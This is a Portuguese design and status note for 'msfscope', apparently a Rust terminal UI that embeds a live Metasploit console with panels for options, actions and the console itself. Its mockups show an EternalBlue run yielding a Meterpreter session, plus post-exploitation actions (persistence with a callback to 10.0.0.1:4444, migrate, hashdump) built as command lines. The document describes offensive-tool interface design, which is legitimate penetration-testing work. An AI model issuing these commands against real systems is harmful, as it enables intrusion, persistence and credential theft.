# Tela de Operação (dentro do Usar)

## Status — v1 implementada

Já no código (working tree): `Shift+R` na tela Usar abre a Operação com um
`msfconsole -q` vivo embutido num PTY (`src/op.rs`, `src/ui/operacao.rs`). Três
regiões como no desenho: opções (cima-esq), ações (baixo-esq), console (direita).

Decisões default que valem nesta v1:
- Deps: `portable-pty` + `tui-term` (terminal de verdade). Compat com ratatui 0.30 ok.
- Console: `msfconsole` completo, já com `use` + `set` do módulo (sem rodar o exploit;
  isso é a ação `run`).
- Sessões: entram como a ação `sessions` (`-l`/`-i`/`-k`), não um bloco à parte.
- Sair (`Esc` num painel): encerra o console (mata o filho). Manter vivo ao navegar
  fica pra depois.

Painéis da esquerda:
- **Cima = comandos do contexto** (o que o `help` mostraria). O contexto é detectado
  pelo prompt vivo: `msf`, `meterpreter` ou `shell`. A lista troca sozinha quando você
  entra numa sessão ou cai num shell.
- **Baixo = args do comando escolhido.** `e` edita a linha de args, `⇧R` monta e manda
  pro console.

Cantos cortados de propósito nesta v1 (upgrades anotados):
- Comandos: tabela **estática** por contexto (espelha o `help`), não parseada do `help`
  vivo ainda.
- Construtor: formulário campo-a-campo (texto e flags on/off), como o Usar

- Listas sem scroll ainda (são curtas).

O que não deu pra verificar automatizado: a interação ao vivo com o msfconsole real
(boot é pesado e precisa do banco). Verificado por teste: plumbing do PTY (saída chega
ao parser) e render dos painéis em 80x24 e 120x40 sem pânico.

---

Design original (mantido como referência da intenção).

## Ideia

Hoje o `Shift+R` na tela Usar sai do msfscope e entrega o terminal a um `msfconsole`
externo. A proposta troca isso: `Shift+R` abre, **dentro** do msfscope, uma tela de
Operação dedicada ao módulo que está rodando — do mesmo jeito que o devscope abre um
projeto sem sair da ferramenta. Não se sai da TUI em momento nenhum.

## Decisão de arquitetura (a que define tudo)

Para ter um console **vivo e interativo** embutido num painel, mantendo **uma só**
instância do framework de pé (então a sessão que você manda pra `background` continua
viva e dá pra listar e interagir), o caminho é hospedar um `msfconsole` num
pseudo-terminal (PTY) e desenhar a saída dele num painel da própria TUI.

- `portable-pty` sobe o `msfconsole` como processo filho preso a um PTY.
- `tui-term` (em cima do `vt100`) renderiza esse terminal dentro do ratatui e cuida de
  cor, cursor e resize.
- Substitui o handoff: nada de `restore()` nem devolver o terminal. O `msfconsole` vive
  enquanto a tela de Operação estiver aberta. Ao fechar a Operação, o console encerra e
  as sessões dele morrem junto — a regra do próprio Metasploit, não dá pra fugir dela.
- **Não é o daemon (msfrpcd).** Sem porta, sem auth, sem subir banco. Uma instância,
  filha do msfscope. Foi o msfrpcd que travou e complicou antes; isto é mais leve.
- **Plano B (se as deps incomodarem):** em vez de emular um terminal, mostrar um
  scrollback de comando/saída em texto puro. Perde readline, tab-complete e o "mexer
  como terminal de verdade". Fica como alternativa, não como padrão.

Impacto conhecido:
- 2 dependências novas (`portable-pty`, `tui-term`). O `#![forbid(unsafe_code)]` do
  msfscope continua: o `unsafe` mora dentro das deps, não no nosso código.
- Os snapshots `insta` não capturam o conteúdo vivo do PTY. A tela de Operação entra nos
  testes com o console num estado determinístico (vazio/placeholder), e a lógica
  (parse de sessões, montagem de comandos) é testada à parte.

## Fluxo

```
Usar (módulo escolhido, options preenchidas)
   │  Shift+R
   ▼
Operação  ── Esc/q ──▶  volta ao Usar
```

- O cabeçalho fixa módulo + alvo + payload da operação.
- Ao voltar com sessão aberta: decisão em aberto (ver Perguntas nº 2).

## As três regiões

```
┌──────────────── cabeçalho (módulo → alvo · payload) ────────────────┐
├───────────── esquerda ─────────────┬──────────── direita ───────────┤
│  OPÇÕES (dinâmicas · scroll)        │                                │
│  tabela de options do módulo        │                                │
│                                     │          CONSOLE               │
├─────────────────────────────────────┤      (altura inteira)          │
│  SESSÕES                            │                                │
│  as sessões vivas desta operação    │                                │
└─────────────────────────────────────┴────────────────────────────────┘
```

- **Esquerda (dividida):** em cima as **OPÇÕES** do módulo (geradas dinamicamente,
  com scroll); embaixo as **AÇÕES** — o que dá pra fazer com o módulo/sessão.
- **Direita (inteira):** o **CONSOLE**, o `msfconsole` vivo.

Ideia central do bloco de baixo: é um **construtor de comando**. Você escolhe uma
ação (persistence, migrate, hashdump, sessões…), dá **Enter** nela pra abrir (abrir
com Enter evita disparar sem querer), e aí os parâmetros dela aparecem como campos
(`-p porta`, `-U`, `-i intervalo`…). Preencher vai montando a linha de comando; o
botão **Enviar** (ou `Shift+R`) joga a linha pronta pro console rodar.

## Layout 120x40 (principal)

```
┌ msfscope · Operação ───────────────────────────────────────────────────────────────────────────────────┐
│ exploit/windows/smb/ms17_010_eternalblue  →  10.0.0.5:445   ·   payload windows/x64/meterpreter/rev_tcp  │
├──────────────── opções · dinâmicas · scroll ─────────┬──────────────────────── console ─────────────────┤
│ NOME        VALOR ATUAL       OBG  DESCRIÇÃO         │ msf6 exploit(ms17_010_eternalblue) > run          │
│ RHOSTS      10.0.0.5           ✓   alvo(s)           │ [*] Started reverse TCP handler on 10.0.0.1:4444  │
│ LHOST       10.0.0.1           ✓   IP de retorno     │ [*] Meterpreter session 1 opened                  │
│ LPORT       4444               ✓   porta de retorno ▓│ meterpreter > _                                   │
├──────────────── ações · o que dá pra fazer ──────────┤                                                   │
│ ▸ persistence       -U -i -p -r                      │                                                   │
│   migrate           pid                              │                                                   │
│   hashdump                                           │                                                   │
│  ── persistence (Enter aberto) ───────────────────── │                                                   │
│   -U  autostart no logon       [x]                   │                                                   │
│   -i  intervalo (s)            [ 30     ]            │                                                   │
│   -p  porta                    [ 4444   ]            │                                                   │
│   -r  IP de retorno            [ 10.0.0.1 ]          │                                                   │
│   → run persistence -U -i 30 -p 4444 -r 10.0.0.1     │                                                   │
│                                      [ Enviar · ⇧R ] │                                                   │
├───────────────────────────────────────────────────────┴───────────────────────────────────────────────┤
│ Tab foco · ↑↓ navega · Enter abre/edita · Enviar/⇧R manda pro console · Esc volta · q sai                │
└──────────────────────────────────────────────────────────────────────────────────────────────────────┘
```

Foco nas **opções**: ↑↓ rola, Enter edita (manda `set NOME valor` no console).
Foco nas **ações**: ↑↓ escolhe; **Enter** abre a ação e carrega os campos dela; Enter
num campo edita; preencher monta a linha (`→`); **Enviar** ou `Shift+R` manda pro console.
Foco no **console** (Tab de novo): digita direto no msfconsole — terminal de verdade
(readline, tab-complete, Ctrl+C vira SIGINT do msf).

## Layout 80x24 (compacto)

Não cabe três regiões. Tab cicla qual ocupa o miolo (console → opções → sessões);
uma faixa fina resume as outras duas.

```
┌ msfscope · Operação ─────────────────────────────────────────────────────────┐
│ ms17_010_eternalblue → 10.0.0.5  ·  payload …/meterpreter/reverse_tcp          │
├────────────────────────────────── console ───────────────────────────────────┤
│ msf6 exploit(ms17_010_eternalblue) > run                                       │
│ [*] Started reverse TCP handler on 10.0.0.1:4444                               │
│ [+] 10.0.0.5:445 - Overflow completed                                          │
│ [*] Meterpreter session 1 opened                                               │
│ meterpreter > _                                                                │
│                                                                                │
├────────────────────────────────────────────────────────────────────────────── ┤
│ opções: 7 (?)   ·   sessões: ● 1 aberta · 2 background                          │
├────────────────────────────────────────────────────────────────────────────── ┤
│ Tab cicla painel · Enter envia · Esc volta · q sai                             │
└────────────────────────────────────────────────────────────────────────────── ┘
```

## Opções (esquerda, cima)

- Tabela das options do módulo: nome, valor atual, obrigatório, descrição.
- Geradas dinamicamente a partir do catálogo que o msfscope já lê (mesmo dado do
  formulário do Usar) e, se útil, do `show options` do console.
- Scroll quando são muitas (↑↓ com o painel em foco).
- Enter numa linha edita o valor e manda `set NOME valor` pro console.

## Ações / construtor de comando (esquerda, baixo)

- Lista do que dá pra fazer com o módulo/sessão atual: `run`/exploit, persistence,
  migrate, hashdump, screenshot, sessões… carregada dinamicamente.
- **Enter** numa ação abre ela e carrega os parâmetros dela como campos. Os campos
  vêm da própria ação/módulo via `show options`/`show advanced` do console vivo —
  não é tabela chumbada; o msfconsole já sabe os parâmetros de cada coisa.
- Preencher os campos monta a linha de comando (mostrada com `→`). **Enviar** ou
  `Shift+R` escreve essa linha no PTY do console e roda.
- Abrir com Enter antes de editar é de propósito: evita disparar ou alterar sem querer.
- Onde ficam as sessões vivas: decisão em aberto (ver Perguntas nº 5).

## Console (direita, inteiro) = PTY

- O `msfconsole` vivo, com cor.
- Com foco, é terminal de verdade: readline, histórico, tab-complete, Ctrl+C.
- `PgUp`/`PgDn` rolam o scrollback quando focado.

## Carregamento dinâmico

- Painel de opções (cima): reusa o catálogo local que o msfscope já lê; troca
  conforme o módulo (exploit/post/aux).
- Painel de ações (baixo): a lista do que dá pra fazer e os campos de cada ação
  vêm do console vivo (`show options`/`show advanced` do módulo/ação carregada),
  então acompanha o que o Metasploit realmente aceita, sem tabela chumbada.

## Perguntas em aberto (decidir na revisão)

1. **Deps novas** (`portable-pty` + `tui-term`): topa, ou prefere o plano B (scrollback
   de texto, sem terminal de verdade)? A sua descrição ("mexer como terminal mesmo") pede
   o embed via PTY; confirmo que é isso.
2. **Voltar pro Usar com sessão aberta**: encerrar o console (perde a sessão) ou manter a
   operação viva em segundo plano e permitir voltar depois? Manter viva = guardar o PTY no
   estado do App enquanto você navega — dá pra fazer, custa mais.
3. **Escopo do console embutido**: roda só o módulo atual (use+set+exploit já aplicados,
   foco total nele) ou é um `msfconsole` completo onde a operação é só o ponto de partida?
4. **Compacto 80x24**: Tab cicla console → opções → ações, confere?
5. **Sessões vivas**: viram uma entrada "sessões" na lista de ações (abre a lista
   e deixa interagir/background/matar), ou um terceiro bloco à parte? A primeira
   mantém o layout de dois blocos à esquerda que você desenhou.
```
